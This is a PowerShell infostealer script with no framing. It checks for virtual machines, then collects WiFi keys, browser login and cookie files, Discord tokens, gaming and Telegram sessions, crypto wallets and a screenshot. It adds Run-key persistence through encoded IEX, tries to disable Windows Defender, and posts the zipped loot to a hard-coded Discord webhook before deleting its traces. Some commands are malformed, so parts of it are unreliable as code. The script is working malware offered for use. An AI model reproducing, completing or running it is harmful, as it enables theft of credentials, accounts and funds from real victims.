# Full In-Memory Stealer v2025 - Hidden, UAC-bypass aware, Anti-VM, Loot to Discord Webhook
$webhook = 'https://discord.com/api/webhooks/1452909362229284975/Zp1yD91fw8NjCJsqGY9hE26yWYw-4ueWuV_yKzywcjzOmUhsotWKnMyrrbXlMXWLkwii'
$lootdir = "$env:APPDATA\loot"  # Use APPDATA if TEMP blocked
ni $lootdir -Force -EA SilentlyContinue | Out-Null

# Anti-VM (skip if VBox/VMware procs/reg/MAC)
if (gp HKLM:\SOFTWARE\Microsoft\Cryptography -EA SilentlyContinue).MachineGuid -match 'VM' -or (gwmi Win32_ComputerSystem).Model -match 'Virtual' -or (netsh lan show profiles) -match '08-00-27' { exit }

# Sysinfo/IP/Screenshot
iwr ipinfo.io/json -UseBasicParsing | sc "$lootdir\sysinfo.txt"
Add-Content "$lootdir\sysinfo.txt" "$(gp HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion -EA SilentlyContinue | ogv Name,ProductName,ReleaseId)"
Add-Content "$lootdir\sysinfo.txt" "HWID: $(gwmi Win32_ComputerSystemProduct).UUID"
Add-Content "$lootdir\sysinfo.txt" "User: $env:USERNAME@$env:COMPUTERNAME"
Add-Content "$lootdir\sysinfo.txt" "IP: $(iwr ipinfo.io/ip -UseBasicParsing).Content"
Add-Type -AssemblyName System.Drawing; [void][Reflection.Assembly]::LoadWithPartialName('System.Drawing'); $img = New-Object System.Drawing.Bitmap([System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Width, [System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Height); $graphics = [System.Drawing.Graphics]::FromImage($img); $graphics.CopyFromScreen(0,0,0,0,$img.PhysicalDimension); $img.Save("$lootdir\screenshot.png", [system.drawing.imaging.imageformat]::Png); $graphics.Dispose(); $img.Dispose()

# WiFi Passwords
netsh wlan export profile key=clear folder=$lootdir | Out-Null; gci $lootdir\Wi-Fi-*.xml | % { rm $_ }; (netsh wlan show profiles) -Match 'All User Profile' | % { $_.Split(':')[1].Trim() } | %{ netsh wlan show profile name="$_" key=clear | sls 'Key Content' | % { Add-Content "$lootdir\wifi.txt" "$($_ -replace 'Key Content\s+:\s+','').Split('`n')[0]" } }

# Browsers (Chrome/FF/Edge PW/Cookies/History/Autofill - DPAPI decrypt)
$browsers = @('Google\Chrome\User Data\Default\Login Data', 'Mozilla\Firefox\Profiles\*\logins.json', 'Microsoft\Edge\User Data\Default\Login Data')
foreach ($bd in $browsers) {
  $paths = gci "$env:LOCALAPPDATA\$bd" -EA SilentlyContinue
  foreach ($p in $paths) {
    $cp = $p.FullName -replace 'History|Login Data|Web Data', 'Cookies|Passwords|Autofill'
    if (Test-Path $cp) { cpi $p.FullName $lootdir\$($p.Name)_$env:COMPUTERNAME; cpi $cp $lootdir\ }
  }
}
# Decrypt Chrome (requires win32crypt equiv - concat strings)
Add-Type -A 'Win32' -EA SilentlyContinue  # DPAPI
sp 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run', 'Updater', { powershell -w h -ep b -c IEX(([System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('''+ [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes((gc $MyInvocation.MyCommand.Path -Raw))) +''')) ) } -EA SilentlyContinue  # Minimal startup if reg write ok

# Discord Token (LevelDB)
$disc = gci "$env:APPDATA\discord\*\Local State" -Recurse -EA SilentlyContinue | gci ..\Local Storage\leveldb\ -Recurse -Incl *.ldb,*.log | sls 'token' | % { $_.Line -match '"(mfa\.[^"]+|[^"]+)"' | ogv 1 } | sc "$lootdir\discord_tokens.txt"

# Steam/Epic/Uplay/Roblox/MC/Telegram/Growtopia
$steam = gci "$env:ProgramFiles(x86)\Steam\config\loginusers.vdf" -EA SilentlyContinue; if($steam){ $steam | gc | sls 'PersonaName\|MostRecent\|SessionID' | sc "$lootdir\steam.txt" }
$epic = "$env:LOCALAPPDATA\EpicGamesLauncher\Saved\Config\Windows\GameUserSettings.ini"; if(Tp $epic){ gc $epic | sls 'Auth' | sc "$lootdir\epic.txt" }
$uplay = "$env:APPDATA\Ubisoft\Ubisoft Game Launcher\cache\sentinel\secure_tokens.bin"; if(Tp $uplay){ cpi $uplay $lootdir\ }
$roblox = "$env:APPDATA\Local\Roblox\.ROBLOSECURITY"; if(Tp $roblox){ gc $roblox | sc "$lootdir\roblox_cookie.txt" }
$mc = gci "$env:APPDATA\.minecraft\sessions" -Recurse -Incl *.json; $mc | gc | sc "$lootdir\minecraft_sessions.txt"
$tg = "$env:APPDATA\Telegram Desktop\tdesktop\tdata\DhtTmp*"; gci $tg -EA SilentlyContinue | cpi $lootdir\telegram_session\
$grow = "$env:APPDATA\Growtopia\Growtopia.exe"; if(Tp $grow){ Add-Content "$lootdir\growtopia.txt" "Found at $grow" }  # Session in mem, screenshot covers

# Crypto Wallets (Exodus/Atomic/Electrum etc.)
$wallets = @('Exodus\exodus.wallet','Electrum\wallets','Atomic\*.wallet')
foreach ($w in $wallets) { gci "$env:APPDATA\$w","$env:LOCALAPPDATA\$w" -Recurse -EA SilentlyContinue | cpi $lootdir\ }

# Disable Defender (if elevated, fallback silent)
ps Set-MpPreference -DisableRealtimeMonitoring $true -DisableBehaviorMonitoring $true -DisableIOAVProtection $true -EA SilentlyContinue | Out-Null

# Zip & Exfil (multipart via Invoke-WebRequest)
cd $lootdir; tar -cf loot.zip . -Force | Out-Null  # Native tar Win10+
$boundary = [guid]::NewGuid().ToString()
$body = @"
--$boundary
Content-Disposition: form-data; name="file"; filename="loot.zip"
Content-Type: application/zip

$([Convert]::ToBase64String([IO.File]::ReadAllBytes('loot.zip')))
--$boundary--
"@
iwr -Uri $webhook -Method Post -ContentType "multipart/form-data; boundary=$boundary" -Body ([Text.Encoding]::UTF8.GetBytes($body)) -UseBasicParsing | Out-Null

# Melt (self-kill task/persistence if any)
schtasks /delete /tn Updater /f -EA SilentlyContinue | Out-Null; rm $lootdir -Recurse -Force -EA SilentlyContinue; # ping -n 2 127.0.0.1 >nul & taskkill /f /im powershell.exe
